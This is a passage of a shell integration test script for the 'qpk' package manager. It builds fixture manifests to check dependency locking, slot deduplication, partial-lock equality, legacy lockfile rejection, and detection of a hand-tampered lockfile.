"$qpk" verify

# 2d & 2e: Stale edge (review 4, 1a) and Late pin (review 4, 1b):
# Lib p (v1.0.0 has x ^1.3; v1.5.0 has x <1.2); r has p ^1; q pins p@v1.0.0 & x ^1.3;
# s has x <1.5; t has x ^1.3 (triggers conflict before q when q is placed last!).
mkdir -p "$tmp/g2-stale/r" "$tmp/g2-stale/q" "$tmp/g2-stale/s" "$tmp/g2-stale/s2" "$tmp/g2-stale/t"
cat > "$tmp/g2-stale/r/quickpack.yaml" <<'YAML'
package:
  name: r
  version: 0.1.0
  license: MIT
libs:
  p:
    source: github
    repo: fixture/g2p
    version: "^1"
YAML
cat > "$tmp/g2-stale/q/quickpack.yaml" <<YAML
package:
  name: q
  version: 0.1.0
  license: MIT
libs:
  p:
    source: github
    repo: fixture/g2p
    rev: "$g2p_v100_sha"
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.3"
YAML
cat > "$tmp/g2-stale/s/quickpack.yaml" <<YAML
package:
  name: s
  version: 0.1.0
  license: MIT
libs:
  s2:
    source: path
    path: $tmp/g2-stale/s2
YAML
cat > "$tmp/g2-stale/s2/quickpack.yaml" <<'YAML'
package:
  name: s2
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "<1.5"
YAML
cat > "$tmp/g2-stale/t/quickpack.yaml" <<'YAML'
package:
  name: t
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.3"
YAML

# Early pin (q before conflict point t):
mkdir "$tmp/g2-early-pin"
cd "$tmp/g2-early-pin"
cat > quickpack.yaml <<YAML
package:
  name: stale1ab
libs:
  q:
    source: path
    path: $tmp/g2-stale/q
  r:
    source: path
    path: $tmp/g2-stale/r
  s:
    source: path
    path: $tmp/g2-stale/s
  t:
    source: path
    path: $tmp/g2-stale/t
YAML
: > "$tmp/si-ls.count"
PATH="$tmp/si-bin:$PATH" "$qpk" lock
ls_stale_early=$(wc -l < "$tmp/si-ls.count" | tr -d ' ')
if [ "$ls_stale_early" -ne 2 ]; then
  echo "Group 2d: expected 2 ls-remote calls (p and x), got $ls_stale_early" >&2
  exit 1
fi
"$qpk" install --frozen
test "$(cat .quickpack/libs/p/p.txt)" = p-1.0.0
test "$(cat .quickpack/backends/x/data.txt)" = v1.3.0
"$qpk" verify

# Late pin (r -> p@v1.5.0 -> x <1.2, then t -> x ^1.3 CONFLICTS before q is visited!):
mkdir "$tmp/g2-late-pin"
cd "$tmp/g2-late-pin"
cat > quickpack.yaml <<YAML
package:
  name: stale1ab
libs:
  r:
    source: path
    path: $tmp/g2-stale/r
  t:
    source: path
    path: $tmp/g2-stale/t
  s:
    source: path
    path: $tmp/g2-stale/s
  q:
    source: path
    path: $tmp/g2-stale/q
YAML
: > "$tmp/si-ls.count"
PATH="$tmp/si-bin:$PATH" "$qpk" lock
ls_stale_late=$(wc -l < "$tmp/si-ls.count" | tr -d ' ')
if [ "$ls_stale_late" -ne 2 ]; then
  echo "Group 2e: expected 2 ls-remote calls across late-pin restarts, got $ls_stale_late" >&2
  exit 1
fi
"$qpk" install --frozen
test "$(cat .quickpack/libs/p/p.txt)" = p-1.0.0
test "$(cat .quickpack/backends/x/data.txt)" = v1.3.0
cmp "$tmp/g2-early-pin/quickpack.lock" "$tmp/g2-late-pin/quickpack.lock"
"$qpk" verify

# 2f: PR #678 #418 fixtures (dedup-418*, separate-v020-418, separate-main-418, conflict-418-rev, nongit-418)
mkdir "$tmp/dedup-418"
cd "$tmp/dedup-418"
cat > quickpack.yaml <<'YAML'
package:
  name: dedup418
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: v0.1.0
  quickengine:
    source: github
    repo: fixture/mono418
    subdir: packages/quickengine
    rev: v0.1.0
YAML
"$qpk" lock
"$qpk" install --no-build
if grep -q 'quickbatch__qpk_' quickpack.lock; then
  echo "dedup-418: duplicate __qpk_ slot created" >&2
  exit 1
fi
test "$(find .quickpack/libs -maxdepth 1 -name 'quickbatch*' -type d | wc -l)" -eq 1
test -d "$("$qpk" path quickbatch)"
"$qpk" verify
"$qpk" install quickengine --no-build
if grep -q 'quickbatch__qpk_' quickpack.lock; then
  echo "dedup-418: partial install split deduplicated slot" >&2
  exit 1
fi
test "$(find .quickpack/libs -maxdepth 1 -name 'quickbatch*' -type d | wc -l)" -eq 1
"$qpk" verify

mkdir "$tmp/separate-v020-418"
cd "$tmp/separate-v020-418"
cat > quickpack.yaml <<'YAML'
package:
  name: sepv020
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: v0.2.0
  quickengine:
    source: github
    repo: fixture/mono418
    subdir: packages/quickengine
    rev: v0.1.0
YAML
"$qpk" lock
"$qpk" install --frozen
grep -q 'quickbatch__qpk_' quickpack.lock
grep -Fxq qb-020 .quickpack/libs/quickbatch/lib.txt
qb_suf=$(find .quickpack/libs -maxdepth 1 -name 'quickbatch__qpk_*' -type d | head -n 1)
grep -Fxq qb-010 "$qb_suf/lib.txt"
"$qpk" verify

mkdir "$tmp/separate-main-418"
cd "$tmp/separate-main-418"
cat > quickpack.yaml <<'YAML'
package:
  name: sepmain
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: main
  quickengine:
    source: github
    repo: fixture/mono418
    subdir: packages/quickengine
    rev: v0.1.0
YAML
"$qpk" lock
"$qpk" install --frozen
grep -q 'quickbatch__qpk_' quickpack.lock
grep -Fxq qb-untagged .quickpack/libs/quickbatch/lib.txt
qb_suf_m=$(find .quickpack/libs -maxdepth 1 -name 'quickbatch__qpk_*' -type d | head -n 1)
grep -Fxq qb-010 "$qb_suf_m/lib.txt"
"$qpk" verify

mkdir -p "$tmp/rev-parents/parent_range" "$tmp/rev-parents/parent_rev_tag" "$tmp/rev-parents/parent_rev_sha" \
  "$tmp/rev-parents/parent_rev_v020" "$tmp/rev-parents/parent_range_be" "$tmp/rev-parents/parent_rev_v020_be"
cat > "$tmp/rev-parents/parent_range/quickpack.yaml" <<'YAML'
package:
  name: parent_range
  version: 0.1.0
  license: MIT
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    version: "^0.1.0"
YAML
cat > "$tmp/rev-parents/parent_rev_tag/quickpack.yaml" <<'YAML'
package:
  name: parent_rev_tag
  version: 0.1.0
  license: MIT
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: v0.1.0
YAML
cat > "$tmp/rev-parents/parent_rev_sha/quickpack.yaml" <<YAML
package:
  name: parent_rev_sha
  version: 0.1.0
  license: MIT
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: "$qb_010_sha"
YAML
cat > "$tmp/rev-parents/parent_rev_v020/quickpack.yaml" <<'YAML'
package:
  name: parent_rev_v020
  version: 0.1.0
  license: MIT
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: v0.2.0
YAML
cat > "$tmp/rev-parents/parent_range_be/quickpack.yaml" <<'YAML'
package:
  name: parent_range_be
  version: 0.1.0
  license: MIT
backends:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    version: "^0.1.0"
YAML
cat > "$tmp/rev-parents/parent_rev_v020_be/quickpack.yaml" <<'YAML'
package:
  name: parent_rev_v020_be
  version: 0.1.0
  license: MIT
backends:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    rev: v0.2.0
YAML

for form in tag sha; do
  mkdir "$tmp/dedup-418-rev-$form"
  cd "$tmp/dedup-418-rev-$form"
  cat > quickpack.yaml <<YAML
package:
  name: dedup418rev$form
libs:
  parent_range:
    source: path
    path: $tmp/rev-parents/parent_range
  parent_rev_$form:
    source: path
    path: $tmp/rev-parents/parent_rev_$form
YAML
  "$qpk" lock
  "$qpk" install --frozen
  if grep -q 'quickbatch__qpk_' quickpack.lock; then
    echo "dedup-418-rev-$form: duplicate __qpk_ slot created in reverse visit order" >&2
    exit 1
  fi
  test "$(find .quickpack/libs -maxdepth 1 -name 'quickbatch*' -type d | wc -l)" -eq 1
  "$qpk" verify
done

# conflict-418-rev: lib splits into 2 commit-keyed slots; backend singleton conflicts with pin hint!
mkdir "$tmp/conflict-418-lib"
cd "$tmp/conflict-418-lib"
cat > quickpack.yaml <<YAML
package:
  name: conflict418lib
libs:
  parent_range:
    source: path
    path: $tmp/rev-parents/parent_range
  parent_rev_v020:
    source: path
    path: $tmp/rev-parents/parent_rev_v020
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(find .quickpack/libs -maxdepth 1 -name 'quickbatch*' -type d | wc -l)" -eq 2
test "$(cat "$("$qpk" path quickbatch --from parent_range)/lib.txt")" = qb-010
test "$(cat "$("$qpk" path quickbatch --from parent_rev_v020)/lib.txt")" = qb-020
"$qpk" verify

mkdir "$tmp/conflict-418-rev"
cd "$tmp/conflict-418-rev"
cat > quickpack.yaml <<YAML
package:
  name: conflict418rev
libs:
  parent_range_be:
    source: path
    path: $tmp/rev-parents/parent_range_be
  parent_rev_v020_be:
    source: path
    path: $tmp/rev-parents/parent_rev_v020_be
YAML
if "$qpk" lock >conflict418rev.log 2>&1; then
  echo "conflict-418-rev: singleton backend conflict was unexpectedly accepted" >&2
  exit 1
fi
grep -q "DependencyVersionConflict" conflict418rev.log
grep -q "all must agree on one" conflict418rev.log
# A pin does not overrule the packages that ask.
if grep -q "pin an explicit version" conflict418rev.log; then exit 1; fi

# nongit-418: path is keyed by base inputs alone (one path = one slot); compatible range shares,
# incompatible range fails closed (M26).
mkdir -p "$tmp/nongit-418/dep" "$tmp/nongit-418/mid" "$tmp/nongit-418/mid_bad"
cat > "$tmp/nongit-418/dep/quickpack.yaml" <<'YAML'
package:
  name: localdep
  version: 1.0.0
  license: MIT
YAML
cat > "$tmp/nongit-418/mid/quickpack.yaml" <<YAML
package:
  name: mid
  version: 0.1.0
  license: MIT
libs:
  localdep:
    source: path
    path: $tmp/nongit-418/dep
    version: "^1.0.0"
YAML
cat > "$tmp/nongit-418/mid_bad/quickpack.yaml" <<YAML
package:
  name: mid_bad
  version: 0.1.0
  license: MIT
libs:
  localdep:
    source: path
    path: $tmp/nongit-418/dep
    version: "^2.0.0"
YAML
mkdir "$tmp/nongit-418-proj"
cd "$tmp/nongit-418-proj"
cat > quickpack.yaml <<YAML
package:
  name: nongit418
libs:
  localdep:
    source: path
    path: $tmp/nongit-418/dep
    rev: pin-a
  mid:
    source: path
    path: $tmp/nongit-418/mid
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(find .quickpack/libs -maxdepth 1 -name 'localdep*' -type d | wc -l)" -eq 1
"$qpk" verify
cat > quickpack.yaml <<YAML
package:
  name: nongit418
libs:
  localdep:
    source: path
    path: $tmp/nongit-418/dep
    rev: pin-a
  mid_bad:
    source: path
    path: $tmp/nongit-418/mid_bad
YAML
if "$qpk" lock >nongit_bad.log 2>&1; then
  echo "nongit-418: incompatible path range was accepted" >&2
  exit 1
fi
grep -q "DependencyVersionConflict" nongit_bad.log

# ------------------------------------------------------------------------------
# Group 3: Partial vs Full Equality (i)-(vi)
# ------------------------------------------------------------------------------
mkdir -p "$tmp/g3/z_v1" "$tmp/g3/y_v2" "$tmp/g3/z_lt14" "$tmp/g3/y_v13" \
  "$tmp/g3/z_pin13" "$tmp/g3/w_v1" "$tmp/g3/y_v1" "$tmp/g3/be_v1" "$tmp/g3/be_pin13"
cat > "$tmp/g3/z_v1/quickpack.yaml" <<'YAML'
package:
  name: z
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1"
YAML
cat > "$tmp/g3/y_v2/quickpack.yaml" <<'YAML'
package:
  name: yy
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^2"
YAML
cat > "$tmp/g3/z_lt14/quickpack.yaml" <<'YAML'
package:
  name: z
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: ">=1.0 <1.4"
YAML
cat > "$tmp/g3/y_v13/quickpack.yaml" <<'YAML'
package:
  name: yy
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.3"
YAML
cat > "$tmp/g3/z_pin13/quickpack.yaml" <<YAML
package:
  name: z
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
YAML
cat > "$tmp/g3/w_v1/quickpack.yaml" <<'YAML'
package:
  name: w
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1"
YAML
cat > "$tmp/g3/y_v1/quickpack.yaml" <<'YAML'
package:
  name: yy
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1"
YAML
cat > "$tmp/g3/be_v1/quickpack.yaml" <<'YAML'
package:
  name: z
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.0"
YAML
cat > "$tmp/g3/be_pin13/quickpack.yaml" <<YAML
package:
  name: yy
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
YAML

# 3(i) M17: partial `qpk lock yy` == full `qpk lock`, then cold --frozen passes!
mkdir "$tmp/g3-i-part" "$tmp/g3-i-full"
cd "$tmp/g3-i-part"
cat > quickpack.yaml <<YAML
package:
  name: g3i
libs:
  z:
    source: path
    path: $tmp/g3/z_v1
YAML
"$qpk" lock
# The installed copy of the lock confirms its entries after the edit of quickpack.yaml below.
"$qpk" install --frozen
cp -Rp . "$tmp/g3-i-full/"
for dir in "$tmp/g3-i-part" "$tmp/g3-i-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g3i
libs:
  yy:
    source: path
    path: $tmp/g3/y_v2
  z:
    source: path
    path: $tmp/g3/z_v1
YAML
done
(cd "$tmp/g3-i-part" && "$qpk" lock yy)
(cd "$tmp/g3-i-full" && "$qpk" lock)
cmp "$tmp/g3-i-part/quickpack.lock" "$tmp/g3-i-full/quickpack.lock"
(cd "$tmp/g3-i-part" && rm -rf .quickpack && "$qpk" install --frozen && "$qpk" verify)

# 3(ii): Kept z needs x >=1.0 <1.4 locked at v1.0.0; new yy needs x ^1.3 -> equal locks!
mkdir "$tmp/g3-ii-part" "$tmp/g3-ii-full"
cd "$tmp/g3-ii-part"
cat > quickpack.yaml <<YAML
package:
  name: g3ii
libs:
  z:
    source: path
    path: $tmp/g3/z_lt14
YAML
# Temporarily lock z at v1.0.0 via `=1.0.0`, then edit range to `>=1.0 <1.4` (Decision 8 keeps v1.0.0!).
cat > "$tmp/g3/z_lt14/quickpack.yaml" <<'YAML'
package:
  name: z
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "=1.0.0"
YAML
"$qpk" lock
"$qpk" install
test "$(cat .quickpack/libs/x/data.txt)" = v1.0.0
cat > "$tmp/g3/z_lt14/quickpack.yaml" <<'YAML'
package:
  name: z
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: ">=1.0 <1.4"
YAML
"$qpk" lock
"$qpk" install
test "$(cat .quickpack/libs/x/data.txt)" = v1.0.0
cp -Rp . "$tmp/g3-ii-full/"
for dir in "$tmp/g3-ii-part" "$tmp/g3-ii-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g3ii
libs:
  z:
    source: path
    path: $tmp/g3/z_lt14
  yy:
    source: path
    path: $tmp/g3/y_v13
YAML
done
(cd "$tmp/g3-ii-part" && "$qpk" lock yy)
(cd "$tmp/g3-ii-full" && "$qpk" lock)
cmp "$tmp/g3-ii-part/quickpack.lock" "$tmp/g3-ii-full/quickpack.lock"
(cd "$tmp/g3-ii-part" && "$qpk" install && test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 2 && "$qpk" verify)

# 3(iii): Kept z holds x rev:<v1.3.0 sha> and w holds x ^1; new yy needs x ^1 -> yy gets v1.3.0 in both!
mkdir "$tmp/g3-iii-part" "$tmp/g3-iii-full"
cd "$tmp/g3-iii-part"
cat > quickpack.yaml <<YAML
package:
  name: g3iii
libs:
  z:
    source: path
    path: $tmp/g3/z_pin13
  w:
    source: path
    path: $tmp/g3/w_v1
YAML
"$qpk" lock
"$qpk" install --frozen
cp -Rp . "$tmp/g3-iii-full/"
for dir in "$tmp/g3-iii-part" "$tmp/g3-iii-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g3iii
libs:
  z:
    source: path
    path: $tmp/g3/z_pin13
  w:
    source: path
    path: $tmp/g3/w_v1
  yy:
    source: path
    path: $tmp/g3/y_v1
YAML
done
(cd "$tmp/g3-iii-part" && "$qpk" lock yy)
(cd "$tmp/g3-iii-full" && "$qpk" lock)
cmp "$tmp/g3-iii-part/quickpack.lock" "$tmp/g3-iii-full/quickpack.lock"
(cd "$tmp/g3-iii-part" && "$qpk" install && test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1 && test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0 && "$qpk" verify)

# 3(iv): Lock binds backend x ^1.0 to v1.5.0; add transitive backend x rev:<v1.3.0 sha> ->
# partial `qpk lock yy` escalates and yields ONE slot at v1.3.0, equal to fresh lock!
mkdir "$tmp/g3-iv-part" "$tmp/g3-iv-fresh"
cd "$tmp/g3-iv-part"
cat > quickpack.yaml <<YAML
package:
  name: g3iv
libs:
  z:
    source: path
    path: $tmp/g3/be_v1
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(cat .quickpack/backends/x/data.txt)" = v1.5.0
for dir in "$tmp/g3-iv-part" "$tmp/g3-iv-fresh"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g3iv
libs:
  z:
    source: path
    path: $tmp/g3/be_v1
  yy:
    source: path
    path: $tmp/g3/be_pin13
YAML
done
(cd "$tmp/g3-iv-part" && "$qpk" lock yy)
(cd "$tmp/g3-iv-fresh" && "$qpk" lock)
cmp "$tmp/g3-iv-part/quickpack.lock" "$tmp/g3-iv-fresh/quickpack.lock"
(cd "$tmp/g3-iv-part" && "$qpk" install && test "$(cat .quickpack/backends/x/data.txt)" = v1.3.0 && "$qpk" verify)

# 3(iv-b): Multi-slot (libs) kept range edge rebound by newly added pinned commit:
# Lock binds lib x ^1.0 (for z) to v1.5.0; add root yy pinning lib x rev:<v1.3.0 sha>.
# Because libs is multi-slot, `slot()` does not conflict; `checkKeptEdgesRebind` MUST
# detect that kept `z -> x ^1.0` rebinds under tier (a) and escalate so partial `qpk lock yy`
# converges to ONE shared slot at v1.3.0, byte-for-byte equal to full `qpk lock`!
mkdir "$tmp/g3-ivb-part" "$tmp/g3-ivb-full"
cd "$tmp/g3-ivb-part"
cat > quickpack.yaml <<YAML
package:
  name: g3ivb
libs:
  z:
    source: path
    path: $tmp/g3/z_v1
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(cat .quickpack/libs/x/data.txt)" = v1.5.0
cp -Rp . "$tmp/g3-ivb-full/"
for dir in "$tmp/g3-ivb-part" "$tmp/g3-ivb-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g3ivb
libs:
  z:
    source: path
    path: $tmp/g3/z_v1
  yy:
    source: path
    path: $tmp/g3/z_pin13
YAML
done
(cd "$tmp/g3-ivb-part" && "$qpk" lock yy)
(cd "$tmp/g3-ivb-full" && "$qpk" lock)
cmp "$tmp/g3-ivb-part/quickpack.lock" "$tmp/g3-ivb-full/quickpack.lock"
(cd "$tmp/g3-ivb-part" && "$qpk" install && test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1 && z_ivb=$("$qpk" path x --from z) && yy_ivb=$("$qpk" path x --from yy) && test "$z_ivb" = "$yy_ivb" && test "$(cat "$z_ivb/data.txt")" = v1.3.0 && "$qpk" verify)

# 3(v) M18: Lock has transitive x at v1.5.0 kept for z; add root x ^2 and run `qpk lock x` ->
# escalates, root x owns plain x (v2.0.0), equal to full `qpk lock`!
mkdir "$tmp/g3-v-part" "$tmp/g3-v-full"
cd "$tmp/g3-v-part"
cat > quickpack.yaml <<YAML
package:
  name: g3v
libs:
  z:
    source: path
    path: $tmp/g3/z_v1
YAML
"$qpk" lock
"$qpk" install --frozen
cp -Rp . "$tmp/g3-v-full/"
for dir in "$tmp/g3-v-part" "$tmp/g3-v-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g3v
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^2"
  z:
    source: path
    path: $tmp/g3/z_v1
YAML
done
(cd "$tmp/g3-v-part" && "$qpk" lock x)
(cd "$tmp/g3-v-full" && "$qpk" lock)
cmp "$tmp/g3-v-part/quickpack.lock" "$tmp/g3-v-full/quickpack.lock"
(cd "$tmp/g3-v-part" && "$qpk" install && test "$(cat .quickpack/libs/x/data.txt)" = v2.0.0 && test "$(cat "$("$qpk" path x --from z)/data.txt")" = v1.5.0 && "$qpk" verify)

# 3(vi): Checked-in v2 lock pinning x at v1.3.0 (v1.5.0 exists): install/frozen fail LegacyLockfile;
# `qpk lock` migrates to v3 and keeps v1.3.0!
mkdir "$tmp/g3-vi"
cd "$tmp/g3-vi"
cat > quickpack.yaml <<'YAML'
package:
  name: g3vi
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.0"
YAML
cat > quickpack.lock <<YAML
version: 2
resolution: "0000000000000000000000000000000000000000000000000000000000000000"
packages:
  x:
    kind: libs
    source: github
    resolved: git+https://github.com/fixture/g2x.git@$g2x_v130_sha
    version: 1.3.0
    commit: $g2x_v130_sha
    install_path: .quickpack/libs/x
    sha256: sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
    required_by:
      - g3vi
YAML
for args in "install" "install --frozen" "install --offline" "verify"; do
  # shellcheck disable=SC2086
  if "$qpk" $args >v2fail.log 2>&1; then
    echo "3(vi): $args unexpectedly succeeded on v2 lock" >&2
    exit 1
  fi
  grep -q "LegacyLockfile" v2fail.log
  grep -q "qpk lock" v2fail.log
done
"$qpk" lock
grep -q '^version: 5$' quickpack.lock
grep -Fq "commit: $g2x_v130_sha" quickpack.lock
"$qpk" install --frozen
test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0
"$qpk" verify

# ------------------------------------------------------------------------------
# Group 5: PR #678 regressions (P02 adapted parent, P06 requester-bypass)
# ------------------------------------------------------------------------------
# P02: Partial lock under an adapted parent (edges in .quickpack-adapted.yaml).
mkdir -p "$tmp/g5-p02/raw_parent" "$tmp/g5-p02/extra_y"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$tmp/g5-p02/raw_parent/LICENSE"
echo 'pub const ok = true;' > "$tmp/g5-p02/raw_parent/lib.zig"
cat > "$tmp/g5-p02/extra_y/quickpack.yaml" <<'YAML'
package:
  name: extra_y
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.0"
YAML
mkdir "$tmp/g5-p02-part" "$tmp/g5-p02-full"
cd "$tmp/g5-p02-part"
cat > quickpack.yaml <<YAML
package:
  name: g5p02
libs:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
  adapted_parent:
    source: path
    path: $tmp/g5-p02/raw_parent
    adapter:
      kind: raw_asset
      extra_deps:
        x:
          source: github
          repo: fixture/g2x
          version: "^1.0"
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1
cp -Rp . "$tmp/g5-p02-full/"
for dir in "$tmp/g5-p02-part" "$tmp/g5-p02-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g5p02
libs:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
  adapted_parent:
    source: path
    path: $tmp/g5-p02/raw_parent
    adapter:
      kind: raw_asset
      extra_deps:
        x:
          source: github
          repo: fixture/g2x
          version: "^1.0"
  extra_y:
    source: path
    path: $tmp/g5-p02/extra_y
YAML
done
(cd "$tmp/g5-p02-part" && "$qpk" lock extra_y)
(cd "$tmp/g5-p02-full" && "$qpk" lock)
cmp "$tmp/g5-p02-part/quickpack.lock" "$tmp/g5-p02-full/quickpack.lock"
(cd "$tmp/g5-p02-part" && "$qpk" install && test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1 && test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0 && "$qpk" verify)

# P06: yy@1 required x rev:<untagged HEAD> (manifest 1.4.0) sharing root x; bump yy to yy@2
# requiring x ^1.0 -> partial `qpk lock yy` MUST bind tag v1.3.0 (NOT untagged HEAD)!
mkdir -p "$tmp/g5-p06/y_v1" "$tmp/g5-p06/y_v2"
cat > "$tmp/g5-p06/y_v1/quickpack.yaml" <<YAML
package:
  name: yy
  version: 1.0.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g1x
    rev: "$g1x_head_sha"
YAML
cat > "$tmp/g5-p06/y_v2/quickpack.yaml" <<'YAML'
package:
  name: yy
  version: 2.0.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g1x
    version: "^1.0"
YAML
mkdir "$tmp/g5-p06-part" "$tmp/g5-p06-full"
cd "$tmp/g5-p06-part"
cat > quickpack.yaml <<YAML
package:
  name: g5p06
libs:
  x:
    source: github
    repo: fixture/g1x
    rev: "$g1x_head_sha"
  yy:
    source: path
    path: $tmp/g5-p06/y_v1
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1
cp -Rp . "$tmp/g5-p06-full/"
for dir in "$tmp/g5-p06-part" "$tmp/g5-p06-full"; do
  cat > "$dir/quickpack.yaml" <<YAML
package:
  name: g5p06
libs:
  x:
    source: github
    repo: fixture/g1x
    rev: "$g1x_head_sha"
  yy:
    source: path
    path: $tmp/g5-p06/y_v2
YAML
done
(cd "$tmp/g5-p06-part" && "$qpk" lock yy)
(cd "$tmp/g5-p06-full" && "$qpk" lock)
cmp "$tmp/g5-p06-part/quickpack.lock" "$tmp/g5-p06-full/quickpack.lock"
(cd "$tmp/g5-p06-part" && "$qpk" install && test "$(cat .quickpack/libs/x/data.txt)" = head-1.4.0 && test "$(cat "$("$qpk" path x --from yy)/data.txt")" = v1.3.0 && "$qpk" verify)

# ------------------------------------------------------------------------------
# Group 6: Self-pinned install without lock + Hand-made v3 M22 lock fails UnboundEdge
# ------------------------------------------------------------------------------
mkdir "$tmp/g6-selfpin"
cd "$tmp/g6-selfpin"
cat > quickpack.yaml <<YAML
package:
  name: g6selfpin
libs:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
  localp:
    source: path
    path: $tmp/nongit-418/dep
YAML
test ! -e quickpack.lock
: > "$tmp/si-ls.count"
PATH="$tmp/si-bin:$PATH" "$qpk" install
test "$(wc -l < "$tmp/si-ls.count" | tr -d ' ')" -eq 0
test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0
"$qpk" verify

# M22 hand-made v3 lock: slot x is bound to untagged HEAD (want: head), b (installed) requires x ^1.0,
# resolution fingerprint is recomputed to match -> BOTH warm and cold `--frozen` fail UnboundEdge with 0 ls-remote!
mkdir "$tmp/g6-m22"
cd "$tmp/g6-m22"
cat > quickpack.yaml <<YAML
package:
  name: g6m22
libs:
  x:
    source: github
    repo: fixture/g1x
  b:
    source: path
    path: $tmp/g1-b
YAML
"$qpk" lock --endpoint metal --device apple-m5-max
"$qpk" install --frozen --endpoint metal --device apple-m5-max
# Tamper lock into M22 state: delete b's valid v1.3.0 suffixed slot and point nothing (or untagged HEAD) at b,
# recomputing `resolution` so preflight reaches the warm transitive check!
qs_run_python_block python3 - "$tmp/g6-m22/quickpack.lock" "$tmp/g6-m22/quickpack.yaml" "$qpk" <<'PY'
import hashlib, pathlib, re, struct, sys

lock_p = pathlib.Path(sys.argv[1])
text = lock_p.read_text()
# Drop the suffixed x__qpk_* entry so only plain x (HEAD) and b remain!
lines = text.splitlines(True)
out = []
skip = False
for ln in lines:
    if re.match(r"^      x__qpk_[0-9a-f]+:\n$", ln):
        skip = True
        continue
    if skip and re.match(r"^      [^ ]", ln):
        skip = False
    if not skip:
        out.append(ln)
tampered = "".join(out)
# Compute canonical manifest serialization matching Manifest.serializeForFingerprint(true).
# Read actual manifest to extract b's path.
m_text = pathlib.Path(sys.argv[2]).read_text()
b_path = re.search(r"path: (.+)", m_text).group(1).strip()
proj = (
    "schema: 1\npackage:\n  name: g6m22\n\nlibs:\n"
    f"  b:\n    source: path\n    path: {b_path}\n"
    "  x:\n    source: github\n    repo: fixture/g1x\n"
).encode()
sec_m = re.search(r'^  ([^:\n]+):\n', tampered, flags=re.M)
assert sec_m, tampered
sec_key = sec_m.group(1).strip().strip('"').encode()
pkg_m = re.search(r'^    packages:\n((?:      .*\n)+)', tampered, flags=re.M)
assert pkg_m, tampered
pkgs_canon = ("packages:\n" + "\n".join(line[4:] for line in pkg_m.group(1).splitlines()) + "\n").encode()
h = hashlib.sha256()
recipes = hashlib.sha256(b"").digest()
for field in (b"qpk-resolution-v5", proj, sec_key, b"no-build", recipes, pkgs_canon):
    h.update(struct.pack("<Q", len(field)))
    h.update(field)
new_res = h.hexdigest()
final, n = re.subn(r'^    resolution: "[0-9a-f]{64}"$', f'    resolution: "{new_res}"', tampered, count=1, flags=re.M)
assert n == 1
lock_p.write_text(final)
PY
